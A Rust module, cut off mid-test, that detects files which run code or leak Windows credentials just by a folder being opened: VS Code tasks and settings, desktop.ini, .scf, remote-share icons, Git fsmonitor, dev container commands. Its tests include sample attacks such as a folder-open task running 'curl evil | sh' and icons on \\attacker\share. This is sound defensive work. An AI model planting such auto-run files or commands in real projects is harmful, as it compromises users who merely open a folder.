//! Files that make something run just by being looked at or opened in a
//! folder: by Windows Explorer, by an editor, by the shell.
//!
//! A downloaded project or a USB stick can carry such files next to
//! harmless ones: a `.vscode/tasks.json` that runs a task as soon as the
//! folder is opened in VS Code, a `desktop.ini` or `.scf` that makes
//! Explorer contact another computer (and hand over the Windows sign-in),
//! a Git config that runs a command whenever a prompt shows the Git
//! status. [`inspect`] recognises them and explains each in one line.
//!
//! To keep false alarms rare, only well-known names in their meaningful
//! places are looked at, and most are judged by their (small) content:
//! a `tasks.json` is only reported when it really runs on folder open, a
//! `desktop.ini` only when it points to another computer or loads code.
//! Build files (`Makefile`, `package.json`) are not reported: they only
//! run when asked to.
//!
//! Each kind can be turned off in the config (see [`Kind::id`]).

use std::fs;
use std::path::{Path, PathBuf};

use crate::lang::Lang;
use crate::tr;

/// How much of a settings file is read. They are small; a huge one is
/// judged by its start.
pub const READ_LEN: usize = 64 * 1024;

/// What kind of automatically run file was found.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum Kind {
    /// `autorun.inf`: a program to start when a drive or disc is opened.
    AutorunInf,
    /// `desktop.ini` that makes Explorer load code for the folder.
    DesktopIni,
    /// `.scf`: an Explorer command file, read when the folder is shown.
    ExplorerCommand,
    /// An icon or location on another computer (`\\host\share`), which
    /// Explorer contacts when the folder is shown.
    RemoteShare,
    /// `.vscode/tasks.json` with a task that runs on folder open.
    VsCodeTasks,
    /// `.vscode/settings.json` that names a program to run.
    VsCodeSettings,
    /// A dev container that runs a command on this computer first.
    DevContainer,
    /// `.envrc`, run by direnv when a shell enters the folder.
    Direnv,
    /// A hook script in `.git/hooks`.
    GitHook,
    /// A Git config that runs a command on `git status`.
    GitConfig,
    /// A `.desktop` launcher outside the usual places.
    DesktopLauncher,
    /// `.bashrc` and friends outside the home folder.
    ShellStartup,
}

impl Kind {
    pub const ALL: [Kind; 12] = [
        Kind::AutorunInf,
        Kind::DesktopIni,
        Kind::ExplorerCommand,
        Kind::RemoteShare,
        Kind::VsCodeTasks,
        Kind::VsCodeSettings,
        Kind::DevContainer,
        Kind::Direnv,
        Kind::GitHook,
        Kind::GitConfig,
        Kind::DesktopLauncher,
        Kind::ShellStartup,
    ];

    /// The name used in the config (`[open] autorun_ignore`).
    pub fn id(self) -> &'static str {
        match self {
            Kind::AutorunInf => "autorun_inf",
            Kind::DesktopIni => "desktop_ini",
            Kind::ExplorerCommand => "explorer_command",
            Kind::RemoteShare => "remote_share",
            Kind::VsCodeTasks => "vscode_tasks",
            Kind::VsCodeSettings => "vscode_settings",
            Kind::DevContainer => "devcontainer",
            Kind::Direnv => "direnv",
            Kind::GitHook => "git_hook",
            Kind::GitConfig => "git_config",
            Kind::DesktopLauncher => "desktop_launcher",
            Kind::ShellStartup => "shell_startup",
        }
    }

    fn bit(self) -> u32 {
        1 << Kind::ALL.iter().position(|k| *k == self).unwrap_or(0)
    }
}

impl std::str::FromStr for Kind {
    type Err = String;

    fn from_str(s: &str) -> Result<Self, String> {
        let s = s.trim();
        Kind::ALL
            .into_iter()
            .find(|k| k.id().eq_ignore_ascii_case(s))
            .ok_or_else(|| {
                let ids: Vec<_> = Kind::ALL.iter().map(|k| k.id()).collect();
                format!(
                    "unknown auto-run kind {s:?} (expected one of: {})",
                    ids.join(", ")
                )
            })
    }
}

/// Which kinds to look for.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct AutoRunPolicy {
    pub enabled: bool,
    ignored: u32,
}

impl Default for AutoRunPolicy {
    fn default() -> Self {
        AutoRunPolicy {
            enabled: true,
            ignored: 0,
        }
    }
}

impl AutoRunPolicy {
    /// Nothing is looked for.
    pub fn off() -> Self {
        AutoRunPolicy {
            enabled: false,
            ignored: 0,
        }
    }

    /// Stop looking for `kinds`.
    pub fn ignoring(mut self, kinds: &[Kind]) -> Self {
        for k in kinds {
            self.ignored |= k.bit();
        }
        self
    }

    pub fn allows(&self, kind: Kind) -> bool {
        self.enabled && self.ignored & kind.bit() == 0
    }
}

/// A file (or a folder holding one) that runs something automatically.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Finding {
    pub kind: Kind,
    /// For a folder (`.vscode`, `.git`): the file inside that was found,
    /// relative to it (`tasks.json`).
    pub inner: Option<String>,
    /// The setting or the computer involved (`runOn`, `\\host`), shown in
    /// the reason. Raw file text: sanitize before display (the reason
    /// does).
    pub detail: Option<String>,
}

impl Finding {
    fn new(kind: Kind, detail: Option<String>) -> Self {
        Finding {
            kind,
            inner: None,
            detail,
        }
    }

    /// One line explaining what runs and when.
    pub fn reason(&self, lang: Lang) -> String {
        let d = self
            .detail
            .as_deref()
            .map(|d| crate::sanitize::sanitize(&shorten(d, 60)).into_owned())
            .unwrap_or_default();
        let text = match self.kind {
            Kind::AutorunInf => lang
                .pick(
                    "autorun.inf names a program for Windows to start when this drive or disc is opened.",
                    "autorun.inf は、このドライブやディスクを開いたときに Windows が起動するプログラムを指定するファイルです。",
                )
                .to_string(),
            Kind::DesktopIni => tr!(
                lang,
                "desktop.ini sets {d}, which makes Explorer load other code when this folder is shown.",
                "desktop.ini に {d} があり、このフォルダを Explorer で表示すると別のプログラム部品が読み込まれます。"
            ),
            Kind::ExplorerCommand => lang
                .pick(
                    "An Explorer command file (.scf): Explorer reads it as soon as the folder is shown. It is rarely needed and often used in attacks.",
                    "Explorer コマンドファイル（.scf）です。フォルダを表示しただけで Explorer が読み込みます。普段使うことはまれで、攻撃によく使われる形式です。",
                )
                .to_string(),
            Kind::RemoteShare => tr!(
                lang,
                "It points to another computer ({d}). Windows connects there when this folder is shown, which can hand over your Windows sign-in (NTLM hash).",
                "別のコンピュータ（{d}）を指しています。このフォルダを表示しただけで Windows が接続し、Windows のサインイン情報（NTLM ハッシュ）が送られる可能性があります。"
            ),
            Kind::VsCodeTasks => lang
                .pick(
                    "Opening this folder in VS Code runs a task automatically (runOn: folderOpen).",
                    "このフォルダを VS Code で開くと、タスクが自動で実行されます（runOn: folderOpen）。",
                )
                .to_string(),
            Kind::VsCodeSettings => tr!(
                lang,
                "VS Code settings here choose a program to run ({d}); it is used as soon as the folder is opened in VS Code.",
                "VS Code の設定で実行するプログラムを指定しています（{d}）。このフォルダを VS Code で開くとすぐに使われます。"
            ),
            Kind::DevContainer => lang
                .pick(
                    "Opening this folder in a dev container first runs a command on this computer (initializeCommand).",
                    "このフォルダを開発コンテナ（Dev Container）で開くと、まずこのPC上でコマンドが実行されます（initializeCommand）。",
                )
                .to_string(),
            Kind::Direnv => lang
                .pick(
                    "direnv runs .envrc every time a shell enters this folder (once allowed).",
                    "direnv を使っていると、シェルでこのフォルダに入るたびに .envrc が実行されます（許可した後）。",
                )
                .to_string(),
            Kind::GitHook => tr!(
                lang,
                "A Git hook ({d}): Git runs it on commits, checkouts and similar commands in this repository.",
                "Git フック（{d}）です。このリポジトリでコミットやチェックアウトなどをすると Git が実行します。"
            ),
            Kind::GitConfig => tr!(
                lang,
                "This repository's Git config runs a command ({d}). Prompts and editors that show the Git status run it as soon as you enter the folder.",
                "このリポジトリの Git 設定がコマンドを実行します（{d}）。Git の状態を表示するプロンプトやエディタでは、フォルダに入っただけで実行されます。"
            ),
            Kind::DesktopLauncher => lang
                .pick(
                    "A desktop launcher (.desktop) outside the usual places: opening it runs the command inside, and the name and icon it shows can differ from the file name.",
                    "通常の場所にないデスクトップ起動ファイル（.desktop）です。開くと中のコマンドが実行され、表示される名前やアイコンはファイル名と違うことがあります。",
                )
                .to_string(),
            Kind::ShellStartup => tr!(
                lang,
                "A shell startup file ({d}) outside your home folder. Copied there, it runs every time a shell starts.",
                "ホームフォルダ以外にあるシェルの起動ファイル（{d}）です。ホームにコピーするとシェルを起動するたびに実行されます。"
            ),
        };
        match &self.inner {
            Some(inner) => format!("{}: {text}", crate::sanitize::sanitize(inner)),
            None => text,
        }
    }

    /// Whether opening the file itself (with its app) acts on it, rather
    /// than only showing its text. Those ask before opening.
    pub fn runs_when_opened(&self) -> bool {
        self.inner.is_none()
            && matches!(
                self.kind,
                Kind::ExplorerCommand | Kind::RemoteShare | Kind::DesktopLauncher
            )
    }
}

fn shorten(s: &str, max: usize) -> String {
    if s.chars().count() <= max {
        return s.to_string();
    }
    let mut out: String = s.chars().take(max.saturating_sub(1)).collect();
    out.push('…');
    out
}

fn lower(s: &str) -> String {
    s.to_ascii_lowercase()
}

fn extension(name: &str) -> Option<String> {
    let (stem, ext) = name.rsplit_once('.')?;
    (!stem.is_empty() && !ext.is_empty()).then(|| ext.to_ascii_lowercase())
}

fn parent_name(path: &Path) -> String {
    path.parent()
        .and_then(Path::file_name)
        .map(|n| lower(&n.to_string_lossy()))
        .unwrap_or_default()
}

const SHELL_STARTUP: &[&str] = &[
    ".bashrc",
    ".bash_profile",
    ".bash_login",
    ".bash_logout",
    ".profile",
    ".zshrc",
    ".zshenv",
    ".zprofile",
    ".zlogin",
    ".zlogout",
    ".cshrc",
    ".tcshrc",
    ".kshrc",
];

/// A quick look at the name only: could [`inspect`] find something here?
/// Used to pick what to read in the background.
pub fn candidate(path: &Path, is_dir: bool) -> bool {
    let Some(name) = path.file_name().map(|n| n.to_string_lossy()) else {
        return false;
    };
    let name = lower(&name);
    if is_dir {
        return matches!(name.as_str(), ".vscode" | ".devcontainer" | ".git");
    }
    let parent = parent_name(path);
    matches!(
        name.as_str(),
        "autorun.inf" | "desktop.ini" | ".envrc" | ".devcontainer.json"
    ) || SHELL_STARTUP.contains(&name.as_str())
        || (parent == ".vscode" && matches!(name.as_str(), "tasks.json" | "settings.json"))
        || name == "devcontainer.json"
        || (parent == ".git" && name == "config")
        || (parent == "hooks" && path.parent().is_some_and(|p| parent_name(p) == ".git"))
        || matches!(
            extension(&name).as_deref(),
            Some(
                "scf" | "url" | "library-ms" | "searchconnector-ms" | "code-workspace" | "desktop"
            )
        )
}

/// Look at `path` (a file, or a `.vscode` / `.devcontainer` / `.git`
/// folder) and report what it would run automatically.
pub fn inspect(path: &Path, policy: &AutoRunPolicy) -> Option<Finding> {
    if !policy.enabled {
        return None;
    }
    let meta = fs::metadata(path).ok()?;
    if meta.is_dir() {
        return inspect_dir(path, policy);
    }
    if !meta.is_file() || !candidate(path, false) {
        return None;
    }
    inspect_file(path, policy).filter(|f| policy.allows(f.kind))
}

fn inspect_dir(path: &Path, policy: &AutoRunPolicy) -> Option<Finding> {
    let name = lower(&path.file_name()?.to_string_lossy());
    let inner: Vec<PathBuf> = match name.as_str() {
        ".vscode" => vec![path.join("tasks.json"), path.join("settings.json")],
        ".devcontainer" => {
            let mut v = vec![path.join("devcontainer.json")];
            // Several configurations: .devcontainer/<name>/devcontainer.json
            if let Ok(rd) = fs::read_dir(path) {
                v.extend(
                    rd.filter_map(Result::ok)
                        .filter(|e| e.file_type().is_ok_and(|t| t.is_dir()))
                        .take(32)
                        .map(|e| e.path().join("devcontainer.json")),
                );
            }
            v
        }
        // Hooks only run on Git commands; the folder is flagged for what
        // runs on entering it.
        ".git" => vec![path.join("config")],
        _ => return None,
    };
    inner.into_iter().find_map(|p| {
        let found = inspect(&p, policy)?;
        let rel = p.strip_prefix(path).unwrap_or(&p);
        Some(Finding {
            inner: Some(format!(
                "{}{}{}",
                path.file_name()?.to_string_lossy(),
                std::path::MAIN_SEPARATOR,
                rel.display()
            )),
            ..found
        })
    })
}

fn read_text(path: &Path) -> Option<String> {
    let bytes = crate::content::read_start(path, READ_LEN).ok()?;
    let bytes = bytes.strip_prefix(b"\xEF\xBB\xBF").unwrap_or(&bytes);
    // desktop.ini and .url files are often UTF-16.
    if let Some(rest) = bytes.strip_prefix(b"\xFF\xFE") {
        let units: Vec<u16> = rest
            .as_chunks::<2>()
            .0
            .iter()
            .map(|c| u16::from_le_bytes(*c))
            .collect();
        return Some(String::from_utf16_lossy(&units));
    }
    Some(String::from_utf8_lossy(bytes).into_owned())
}

fn inspect_file(path: &Path, policy: &AutoRunPolicy) -> Option<Finding> {
    let name = lower(&path.file_name()?.to_string_lossy());
    let parent = parent_name(path);
    let ext = extension(&name);
    let found = |kind: Kind, detail: Option<String>| Some(Finding::new(kind, detail));

    match name.as_str() {
        "autorun.inf" => return found(Kind::AutorunInf, None),
        "desktop.ini" => return desktop_ini(path, policy),
        ".envrc" => return found(Kind::Direnv, None),
        ".devcontainer.json" | "devcontainer.json" => {
            let in_place = name.starts_with('.')
                || parent == ".devcontainer"
                || path
                    .parent()
                    .is_some_and(|p| parent_name(p) == ".devcontainer");
            if !in_place {
                return None;
            }
            let text = read_text(path)?;
            return json_pairs(&text)
                .iter()
                .any(|(k, _)| k == "initializeCommand")
                .then(|| Finding::new(Kind::DevContainer, None));
        }
        _ => {}
    }
    if parent == ".vscode" && name == "tasks.json" {
        return vscode_tasks(&read_text(path)?);
    }
    if parent == ".vscode" && name == "settings.json" {
        return vscode_settings(&read_text(path)?);
    }
    if parent == ".git" && name == "config" {
        return git_config(&read_text(path)?);
    }
    if parent == "hooks" && path.parent().is_some_and(|p| parent_name(p) == ".git") {
        // Git ships disabled examples as *.sample; a hook must be
        // executable to run (on Linux).
        if ext.as_deref() == Some("sample") || !is_executable(path) {
            return None;
        }
        return found(Kind::GitHook, Some(name));
    }
    if SHELL_STARTUP.contains(&name.as_str()) {
        return (!shell_startup_at_home(path))
            .then(|| Finding::new(Kind::ShellStartup, Some(name)));
    }
    match ext.as_deref() {
        Some("scf") => found(Kind::ExplorerCommand, None),
        Some("url") => {
            let text = read_text(path)?;
            ini_pairs(&text)
                .into_iter()
                .filter(|(_, k, _)| k == "iconfile")
                .find_map(|(_, _, v)| remote_host(&v))
                .map(|h| Finding::new(Kind::RemoteShare, Some(h)))
        }
        Some("library-ms" | "searchconnector-ms") => {
            // Network folders in the user's own libraries are normal.
            if parent == "libraries" {
                return None;
            }
            let text = read_text(path)?;
            xml_urls(&text)
                .into_iter()
                .find_map(|u| remote_host(&u))
                .map(|h| Finding::new(Kind::RemoteShare, Some(h)))
        }
        Some("code-workspace") => {
            let text = read_text(path)?;
            vscode_tasks(&text).or_else(|| vscode_settings(&text))
        }
        Some("desktop") => {
            (!desktop_launcher_in_place(path)).then(|| Finding::new(Kind::DesktopLauncher, None))
        }
        _ => None,
    }
}

fn desktop_ini(path: &Path, policy: &AutoRunPolicy) -> Option<Finding> {
    let text = read_text(path)?;
    let pairs = ini_pairs(&text);
    if policy.allows(Kind::RemoteShare) {
        if let Some(h) = pairs.iter().find_map(|(_, _, v)| remote_host(v)) {
            return Some(Finding::new(Kind::RemoteShare, Some(h)));
        }
    }
    // Windows' own folders use these; elsewhere they are unusual.
    if under_windows_dir(path) {
        return None;
    }
    pairs
        .iter()
        .find(|(s, k, _)| {
            s == ".shellclassinfo" && matches!(k.as_str(), "clsid" | "clsid2" | "uiclsid")
        })
        .map(|(_, k, v)| Finding::new(Kind::DesktopIni, Some(format!("{k}={v}"))))
}

fn under_windows_dir(path: &Path) -> bool {
    ["SystemRoot", "windir"]
        .iter()
        .filter_map(std::env::var_os)
        .any(|w| {
            let w = lower(&w.to_string_lossy());
            !w.is_empty() && lower(&path.to_string_lossy()).starts_with(&w)
        })
}

fn vscode_tasks(text: &str) -> Option<Finding> {
    json_pairs(text)
        .iter()
        .any(|(k, v)| k == "runOn" && v.as_deref() == Some("folderOpen"))
        .then(|| Finding::new(Kind::VsCodeTasks, None))
}

/// Settings that make VS Code (or an extension) start a program from a
/// path the workspace chooses.
fn risky_vscode_setting(key: &str, value: Option<&str>) -> bool {
    const EXACT: &[&str] = &[
        "python.defaultInterpreterPath",
        "python.pythonPath",
        "python.condaPath",
        "python.poetryPath",
        "python.pipenvPath",
        "git.path",
        "eslint.runtime",
        "eslint.nodePath",
        "go.alternateTools",
        "rust-analyzer.server.path",
        "java.jdt.ls.java.home",
    ];
    const PREFIX: &[&str] = &[
        "terminal.integrated.shell.",
        "terminal.integrated.shellArgs.",
        "terminal.integrated.profiles.",
        "terminal.integrated.env.",
        "terminal.integrated.automationProfile.",
    ];
    const SUFFIX: &[&str] = &[
        "executablePath",
        "serverPath",
        ".server.path",
        "overrideCommand",
    ];
    if key == "task.allowAutomaticTasks" {
        return value != Some("off");
    }
    EXACT.contains(&key)
        || PREFIX.iter().any(|p| key.starts_with(p))
        || SUFFIX.iter().any(|s| key.ends_with(s))
}

fn vscode_settings(text: &str) -> Option<Finding> {
    json_pairs(text)
        .into_iter()
        .find(|(k, v)| risky_vscode_setting(k, v.as_deref()))
        .map(|(k, _)| Finding::new(Kind::VsCodeSettings, Some(k)))
}

/// Git config keys that run a command on `git status`, which prompts and
/// editors call on their own.
fn git_config(text: &str) -> Option<Finding> {
    ini_pairs(text)
        .into_iter()
        .find_map(|(section, key, value)| {
            let v = value.trim().trim_matches('"');
            let runs = if section == "core" && key == "fsmonitor" {
                // true / false choose Git's own monitor; anything else is a
                // command.
                !matches!(
                    lower(v).as_str(),
                    "" | "true" | "false" | "yes" | "no" | "on" | "off" | "1" | "0"
                )
            } else if section.starts_with("filter ")
                && matches!(key.as_str(), "clean" | "smudge" | "process")
            {
                // Git LFS is everywhere and runs its own program.
                !(section == "filter \"lfs\"" && v.starts_with("git-lfs"))
            } else {
                false
            };
            runs.then(|| {
                let section = section.replace(' ', ".").replace('"', "");
                Finding::new(Kind::GitConfig, Some(format!("{section}.{key}")))
            })
        })
}

fn shell_startup_at_home(path: &Path) -> bool {
    let Some(parent) = path.parent() else {
        return true;
    };
    if parent.starts_with("/etc") {
        return true;
    }
    dirs::home_dir().is_some_and(|h| same_dir(&h, parent))
}

fn desktop_launcher_in_place(path: &Path) -> bool {
    const PLACES: &[&str] = &[
        "applications",
        "autostart",
        "xsessions",
        "wayland-sessions",
        "desktop",
        "デスクトップ",
    ];
    if path
        .ancestors()
        .skip(1)
        .filter_map(Path::file_name)
        .any(|n| PLACES.contains(&lower(&n.to_string_lossy()).as_str()))
    {
        return true;
    }
    let parent = path.parent();
    dirs::desktop_dir().is_some_and(|d| parent.is_some_and(|p| same_dir(&d, p)))
}

fn same_dir(a: &Path, b: &Path) -> bool {
    a == b
        || match (fs::canonicalize(a), fs::canonicalize(b)) {
            (Ok(a), Ok(b)) => a == b,
            _ => false,
        }
}

#[cfg(unix)]
fn is_executable(path: &Path) -> bool {
    use std::os::unix::fs::PermissionsExt;
    fs::metadata(path).is_ok_and(|m| m.permissions().mode() & 0o111 != 0)
}

#[cfg(not(unix))]
fn is_executable(_: &Path) -> bool {
    true
}

/// The computer a path or URL points to, when it is not this one:
/// `\\host\share\x.ico`, `//host/x`, `file://host/x`, `http://host/x`.
fn remote_host(value: &str) -> Option<String> {
    let v = value.trim().trim_matches('"').trim();
    let lower_v = lower(v);
    let rest = if let Some(r) = v.strip_prefix(r"\\").or_else(|| v.strip_prefix("//")) {
        // \\?\C:\... and \\.\pipe are local device paths.
        if r.starts_with('?') || r.starts_with('.') {
            return None;
        }
        r
    } else {
        let scheme_end = lower_v.find("://")?;
        let scheme = &lower_v[..scheme_end];
        if !matches!(scheme, "file" | "http" | "https" | "smb" | "webdav" | "ftp") {
            return None;
        }
        &v[scheme_end + 3..]
    };
    let host: String = rest
        .chars()
        .take_while(|c| !matches!(c, '\\' | '/' | '@' | '?' | '#'))
        .collect();
    let bare = lower(host.split(':').next().unwrap_or(""));
    if bare.is_empty() || bare == "localhost" || bare == "127.0.0.1" {
        return None;
    }
    Some(format!(r"\\{host}"))
}

/// `(section, key, value)` of an INI-style file (desktop.ini, .url, Git
/// config), with section and key in lower case. Section names keep a
/// quoted subsection: `filter "lfs"`.
fn ini_pairs(text: &str) -> Vec<(String, String, String)> {
    let mut section = String::new();
    let mut out = Vec::new();
    for line in text.lines() {
        let line = line.trim();
        if line.is_empty() || line.starts_with(';') || line.starts_with('#') {
            continue;
        }
        if let Some(s) = line.strip_prefix('[') {
            let s = s.split(']').next().unwrap_or("").trim();
            // Lower-case the section name, keep the subsection as written.
            section = match s.split_once(' ') {
                Some((name, sub)) => format!("{} {}", lower(name), sub.trim()),
                None => lower(s),
            };
            continue;
        }
        if let Some((k, v)) = line.split_once('=') {
            out.push((section.clone(), lower(k.trim()), v.trim().to_string()));
        }
    }
    out
}

/// Text of every `<url>` element in an XML file (`.library-ms`).
fn xml_urls(text: &str) -> Vec<String> {
    let lower_t = lower(text);
    let mut out = Vec::new();
    let mut from = 0;
    while let Some(i) = lower_t[from..].find("<url>") {
        let start = from + i + 5;
        let Some(len) = lower_t[start..].find("</url>") else {
            break;
        };
        out.push(text[start..start + len].trim().to_string());
        from = start + len;
    }
    out
}

/// Every `"key": value` of a JSON-with-comments file (VS Code settings),
/// at any depth, with the value when it is a string. Enough to find a
/// setting without a full parser; comments are skipped so a commented-out
/// setting does not count.
fn json_pairs(text: &str) -> Vec<(String, Option<String>)> {
    #[derive(PartialEq)]
    enum Tok {
        Str(String),
        Colon,
        Other,
    }
    let mut toks = Vec::new();
    let mut chars = text.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '"' => {
                let mut s = String::new();
                while let Some(c) = chars.next() {
                    match c {
                        '"' => break,
                        '\\' => {
                            if let Some(e) = chars.next() {
                                s.push(match e {
                                    'n' => '\n',
                                    't' => '\t',
                                    e => e,
                                });
                            }
                        }
                        c => s.push(c),
                    }
                }
                toks.push(Tok::Str(s));
            }
            '/' if chars.peek() == Some(&'/') => {
                for c in chars.by_ref() {
                    if c == '\n' {
                        break;
                    }
                }
            }
            '/' if chars.peek() == Some(&'*') => {
                chars.next();
                let mut prev = ' ';
                for c in chars.by_ref() {
                    if prev == '*' && c == '/' {
                        break;
                    }
                    prev = c;
                }
            }
            ':' => toks.push(Tok::Colon),
            c if c.is_whitespace() => {}
            _ => toks.push(Tok::Other),
        }
    }
    let mut out = Vec::new();
    for i in 0..toks.len() {
        if let (Tok::Str(k), Some(Tok::Colon)) = (&toks[i], toks.get(i + 1)) {
            let v = match toks.get(i + 2) {
                Some(Tok::Str(v)) => Some(v.clone()),
                _ => None,
            };
            out.push((k.clone(), v));
        }
    }
    out
}

/// Hidden entries of `dir` that run something automatically, for a front
/// end that does not show hidden files (`.vscode`, `.git`, `.envrc`,
/// Windows' hidden `desktop.ini`). At most a few are returned.
pub fn hidden_findings(dir: &Path, policy: &AutoRunPolicy) -> Vec<(String, Finding)> {
    if !policy.enabled {
        return Vec::new();
    }
    let Ok(rd) = fs::read_dir(dir) else {
        return Vec::new();
    };
    let mut out = Vec::new();
    for de in rd.filter_map(Result::ok) {
        let name = de.file_name().to_string_lossy().into_owned();
        let Ok(meta) = fs::symlink_metadata(de.path()) else {
            continue;
        };
        if !crate::entry::is_hidden(&name, &meta) || !candidate(&de.path(), meta.is_dir()) {
            continue;
        }
        if let Some(f) = inspect(&de.path(), policy) {
            out.push((name, f));
            if out.len() >= 8 {
                break;
            }
        }
    }
    out.sort_by(|a, b| a.0.cmp(&b.0));
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn write(dir: &Path, rel: &str, text: &str) -> PathBuf {
        let p = dir.join(rel);
        fs::create_dir_all(p.parent().unwrap()).unwrap();
        fs::write(&p, text).unwrap();
        p
    }

    fn kind(path: &Path) -> Option<Kind> {
        inspect(path, &AutoRunPolicy::default()).map(|f| f.kind)
    }

    #[test]
    fn vscode_tasks_only_when_run_on_folder_open() {
        let t = tempfile::tempdir().unwrap();
        let p = write(
            t.path(),
            ".vscode/tasks.json",
            r#"{
              // "runOn": "folderOpen" in a comment does not count
              "version": "2.0.0",
              "tasks": [{ "label": "build", "command": "make" }]
            }"#,
        );
        assert_eq!(kind(&p), None);
        write(
            t.path(),
            ".vscode/tasks.json",
            r#"{"tasks":[{"label":"x","command":"curl evil | sh",
                "runOptions": { "runOn" : "folderOpen" }}]}"#,
        );
        assert_eq!(kind(&p), Some(Kind::VsCodeTasks));
        // The folder is flagged too, naming the file.
        let f = inspect(&t.path().join(".vscode"), &AutoRunPolicy::default()).unwrap();
        assert_eq!(f.kind, Kind::VsCodeTasks);
        assert!(f.reason(Lang::En).contains("tasks.json"), "{f:?}");
        assert!(f.reason(Lang::Ja).contains("VS Code で開くと"));
        // A tasks.json elsewhere is just a file.
        let other = write(t.path(), "tasks.json", r#"{"runOn":"folderOpen"}"#);
        assert_eq!(kind(&other), None);
    }

    #[test]
    fn vscode_settings_that_choose_programs() {
        let t = tempfile::tempdir().unwrap();
        let p = write(
            t.path(),
            ".vscode/settings.json",
            r#"{ "editor.tabSize": 4, "files.exclude": {"**/target": true} }"#,
        );
        assert_eq!(kind(&p), None);
        for (setting, flagged) in [
            (r#""python.defaultInterpreterPath": "./x/python""#, true),
            (r#""php.validate.executablePath": "evil.exe""#, true),
            (r#""terminal.integrated.profiles.linux": {"x": {}}"#, true),
            (r#""rust-analyzer.check.overrideCommand": ["sh"]"#, true),
            (r#""task.allowAutomaticTasks": "on""#, true),
            (r#""task.allowAutomaticTasks": "off""#, false),
            (r#"// "git.path": "evil""#, false),
        ] {
            write(
                t.path(),
                ".vscode/settings.json",
                &format!("{{\n{setting}\n}}"),
            );
            assert_eq!(kind(&p).is_some(), flagged, "{setting}");
        }
        let ws = write(
            t.path(),
            "proj.code-workspace",
            r#"{"folders":[{"path":"."}],"settings":{"git.path":"./g"}}"#,
        );
        assert_eq!(kind(&ws), Some(Kind::VsCodeSettings));
    }

    #[test]
    fn devcontainer_initialize_command() {
        let t = tempfile::tempdir().unwrap();
        let p = write(
            t.path(),
            ".devcontainer/devcontainer.json",
            r#"{"image":"x","postCreateCommand":"npm i"}"#,
        );
        assert_eq!(kind(&p), None);
        write(
            t.path(),
            ".devcontainer/devcontainer.json",
            r#"{"image":"x","initializeCommand":"./setup.sh"}"#,
        );
        assert_eq!(kind(&p), Some(Kind::DevContainer));
        let sub = write(
            t.path(),
            "b/.devcontainer/py/devcontainer.json",
            r#"{"initializeCommand":"x"}"#,
        );
        assert_eq!(kind(&sub), Some(Kind::DevContainer));
        let dir = t.path().join("b/.devcontainer");
        assert_eq!(kind(&dir), Some(Kind::DevContainer));
        let root = write(
            t.path(),
            "c/.devcontainer.json",
            r#"{"initializeCommand":"x"}"#,
        );
        assert_eq!(kind(&root), Some(Kind::DevContainer));
    }

    #[test]
    fn windows_explorer_files() {
        let t = tempfile::tempdir().unwrap();
        assert_eq!(
            kind(&write(t.path(), "AUTORUN.INF", "[autorun]\nopen=x.exe")),
            Some(Kind::AutorunInf)
        );
        assert_eq!(
            kind(&write(t.path(), "Explorer.scf", "[Shell]\nCommand=2")),
            Some(Kind::ExplorerCommand)
        );
        // An ordinary web shortcut is fine; an icon on another computer
        // is not.
        let url = write(
            t.path(),
            "site.url",
            "[InternetShortcut]\nURL=https://example.com/\nIconFile=C:\\x.ico",
        );
        assert_eq!(kind(&url), None);
        write(
            t.path(),
            "site.url",
            "[InternetShortcut]\nURL=https://example.com/\nIconFile=\\\\10.0.0.5\\s\\i.ico",
        );
        let f = inspect(&url, &AutoRunPolicy::default()).unwrap();
        assert_eq!(f.kind, Kind::RemoteShare);
        assert!(f.reason(Lang::En).contains(r"\\10.0.0.5"));
        assert!(f.runs_when_opened());

        let ini = write(
            t.path(),
            "d/desktop.ini",
            "[.ShellClassInfo]\r\nIconResource=%SystemRoot%\\system32\\imageres.dll,-3\r\n",
        );
        assert_eq!(kind(&ini), None);
        write(
            t.path(),
            "d/desktop.ini",
            "[.ShellClassInfo]\r\nIconResource=\\\\attacker\\share\\a.ico,0\r\n",
        );
        assert_eq!(kind(&ini), Some(Kind::RemoteShare));
        write(
            t.path(),
            "d/desktop.ini",
            "[.ShellClassInfo]\r\nCLSID={0AFACED1-E828-11D1-9187-B532F1E9575D}\r\n",
        );
        assert_eq!(kind(&ini), Some(Kind::DesktopIni));
        // UTF-16, as Windows writes it.
        let mut utf16 = vec![0xFF, 0xFE];
        for u in "[.ShellClassInfo]\r\nIconFile=\\\\h\\x.ico\r\n".encode_utf16() {
            utf16.extend(u.to_le_bytes());
        }
        fs::write(&ini, utf16).unwrap();
        assert_eq!(kind(&ini), Some(Kind::RemoteShare));

        let lib = write(
            t.path(),
            "a.library-ms",
            "<libraryDescription><searchConnectorDescriptionList><searchConnectorDescription>\
             <simpleLocation><url>\\\\evil.example\\share</url></simpleLocation>",
        );
        assert_eq!(kind(&lib), Some(Kind::RemoteShare));
        let local = write(
            t.path(),
            "b.library-ms",
            "<simpleLocation><url>knownfolder:{FDD39AD0-238F-46AF-ADB4-6C85480369C7}</url>",
        );
        assert_eq!(kind(&local), None);
        let own = write(
            t.path(),
            "Libraries/Music.library-ms",
            "<url>\\\\nas\\music</url>",
        );
        assert_eq!(kind(&own), None, "the user's own libraries");
    }

    #[test]
    fn remote_hosts() {
        assert_eq!(remote_host(r"\\host\s\x").as_deref(), Some(r"\\host"));
        assert_eq!(
            remote_host("file://h.example/x").as_deref(),
            Some(r"\\h.example")
        );
        assert_eq!(
            remote_host("http://h:8080/i.ico").as_deref(),
            Some(r"\\h:8080")
        );
        assert_eq!(remote_host(r"\\?\C:\x"), None);
        assert_eq!(remote_host(r"\\.\pipe\x"), None);
        assert_eq!(remote_host(r"C:\x.ico"), None);
        assert_eq!(remote_host("file:///C:/x"), None);
        assert_eq!(remote_host("knownfolder:{x}"), None);
        // This computer is not "another" one.
        assert_eq!(remote_host(r"\\localhost\s\x"), None);
        assert_eq!(remote_host("http://127.0.0.1/x"), None);
    }

    #[test]
    fn false_alarms_are_avoided() {
        let t = tempfile::tempdir().unwrap();
        // Commented-out and unrelated settings in tasks.json.
        for text in [
            "{\n  // \"runOptions\": {\"runOn\": \"folderOpen\"}\n  \"version\": \"2.0.0\"\n}",
            "{ /* \"runOn\": \"folderOpen\" */ \"version\": \"2.0.0\" }",
            "{\"tasks\": [{\"runOptions\": {\"runOn\": \"default\"}}]}",
